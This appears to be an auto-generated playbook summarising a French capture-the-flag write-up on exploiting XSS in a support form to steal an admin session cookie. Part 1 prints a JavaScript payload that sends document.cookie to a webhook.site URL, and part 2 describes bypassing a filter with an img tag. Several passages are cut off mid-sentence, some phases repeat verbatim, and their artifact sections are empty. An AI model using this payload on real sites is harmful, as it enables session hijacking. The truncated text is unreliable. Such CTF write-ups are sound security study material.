# Internal Support 1 & 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E6EA691859D4BAC4`
> Repository: apoirrier/CTFs-writeups
> Original path: DGHack2020/Web/InternalSupport.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2020/Web/InternalSupport.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** DGHack 2020
**Difficulty:** 

## Description

On arrive sur la page d'accueil du site web. On crée un compte. Une fois inscrit et connecté, il n'y a qu'une seule action intéressante à faire : envoyer un message pour le support. Ce message est ensuite envoyé à l'admin et affiché sur notre écran. Cela fait très fortement penser à une attaque reflected XSS, dans laquelle on injecte du code malveillant que l'admin va exécuter quand il lira notre requête. Effectivement, si on rentre alert(1) dans le message, l'alerte d'exécute de notre côté. Reste maintenant à injecter du code malveillant.

## Concept

Reproduce the documented solution for Internal Support 1 & 2 and recover the flag.

## Objective

Reproduce the documented solution for Internal Support 1 & 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- Solution de la partie 1
- Solution 2
- Solution 2 (command 2)

## Phases

### exploitation: Solution de la partie 1

Le but est de se connecter en tant qu'administrateur. Trouver le mot de passe n'est pas la bonne solution d'après l'énoncé, il faut donc trouver un autre moyen. Si j'observe mes cookies, je remarque un cookie de session. Et là surprise ! Le cookie n'est pas en http only, ce qui signifie que les scripts js peuvent y accéder. Le script suivant permet donc de récupérer le cookie, puis de l'envoyer sur un webhook pour que je puisse accéder à la réponse. Après quelques secondes j'obtiens le cookie ad

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("GET", "https://webhook.site/e4e61709-8764-4b2a-ba78-62094b66649d?cookie=" + document.cookie);
xhr.send();

### exploitation: Solution 2

Pour le second site qui est exactement similaire, la même méthode ne fonctionne pas car le formulaire détecte le code malveillant. Ce n'est toutefois pas un problème puisqu'on peut facilement contourner le problème grâce à une balise img à la place de script. La même technique fonctionne, et j'obtiens le cookie admin. Cependant, un nouveau mécanisme de défense est apparent: Malheureusement, spoofer l'adresse ip, même si on arrivait à trouver la bonne, ne serait pas d'une grande aide puisqu'on n'

Documented artifact:

### exploitation: Solution 2 (command 2)

Pour le second site qui est exactement similaire, la même méthode ne fonctionne pas car le formulaire détecte le code malveillant. Ce n'est toutefois pas un problème puisqu'on peut facilement contourner le problème grâce à une balise img à la place de script. La même technique fonctionne, et j'obtiens le cookie admin. Cependant, un nouveau mécanisme de défense est apparent: Malheureusement, spoofer l'adresse ip, même si on arrivait à trouver la bonne, ne serait pas d'une grande aide puisqu'on n'

Documented artifact:

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DGHack2020/Web/InternalSupport.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2020/Web/InternalSupport.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
